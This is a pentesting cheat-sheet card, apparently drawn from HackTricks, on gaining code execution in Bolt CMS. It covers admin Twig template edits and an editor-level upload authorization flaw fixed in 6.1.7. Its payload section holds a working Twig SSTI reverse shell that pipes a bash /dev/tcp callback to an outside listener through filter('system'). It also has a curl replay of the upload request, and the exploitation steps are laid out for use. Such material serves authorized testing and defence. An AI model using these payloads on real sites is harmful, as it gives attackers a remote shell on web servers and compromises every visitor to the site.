# Bolt CMS — Twig template-edit & editor async-upload RCE

`network-services-pentesting/pentesting-web/bolt-cms.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/bolt-cms.md)

> Bolt CMS lets a back-end admin (or, on <=6.1.6, a ROLE_EDITOR) plant attacker-controlled Twig into a rendered theme template and reach code execution via Twig SSTI.

## Fire when you see (fingerprints)
- Back-end login path /bolt
- Routes like /bolt/file-edit/config?file=/bolt/config.yaml and /bolt/file-edit/themes?file=/base-2021/index.twig
- Async upload controller /bolt/async/upload?location=themes&path=<theme>
- Twig templates (index.twig) in themes dir, default theme names e.g. base-2021
- _csrf_token field named for 'upload' operation
- templateselect field on editable ContentTypes
- Bolt/Symfony stack, configurable /bolt backend prefix


## Detection
- Log into /bolt, read Configuration -> View Configuration -> Main Configuration to recover active theme name
- Create inert template poc.twig containing BOLT-TWIG-{{ 7 * 7 }}; response containing BOLT-TWIG-49 proves controlled template evaluation
- For editor chain: confirm upload permission, twig in accept_file_types, writable theme dir, a ContentType with a templateselect field
- Invalid-token or disallowed-extension response does NOT prove the authz flaw is fixed — retest with valid token + inert allowed file


## Exploitation
- Admin path: File management -> View & edit templates, edit a rendered template (index.twig), insert Twig SSTI, Maintenance -> Clear the cache, request the page
- Editor path (<=6.1.6, CVE/GHSA-m2j9-f9xw-xxgw): capture session cookie + upload _csrf_token from a normal upload widget, replay multipart upload redirecting destination to location=themes&path=<theme>, select uploaded .twig in a record's templateselect, save, preview public record
- Escalate from SSTI marker to Twig PHP callback payloads once evaluation confirmed


## Escalation
- Twig filter('system') exposure -> reverse shell / full RCE as web-server user
- Editor-level account -> code execution without admin (privilege escalation)


## Bypasses
- Editor async-upload controller validates CSRF token, constrains path to selected location, enforces extension/size — but failed to authorize caller for the requested location (missing managefiles:<location>), fixed in 6.1.7


## Payloads
```
{{ ['bash -c "bash -i >& /dev/tcp/10.10.14.14/4444 0>&1"'] | filter('system') }}
BOLT-TWIG-{{ 7 * 7 }}  (inert confirmation; expect BOLT-TWIG-49)
curl -sS -b cookies.txt -F "_csrf_token=$TOKEN" -F "file=@poc.twig;type=text/plain" 'https://target/bolt/async/upload?location=themes&path=base-2021'
```


## Tools
- curl (multipart replay)
- Burp (capture/replay upload + CSRF token)


## Notes
- Payload support depends on Bolt/Twig version and exposed functions/filters — verify config, do not assume
- Template editing changes live files affecting every visitor: back up original, use benign proof, restore immediately
- Bolt 6.1.7 enforces managefiles:<location> permission to fix the editor chain


## Related
- pentesting-web/ssti-server-side-template-injection (Twig/PHP)
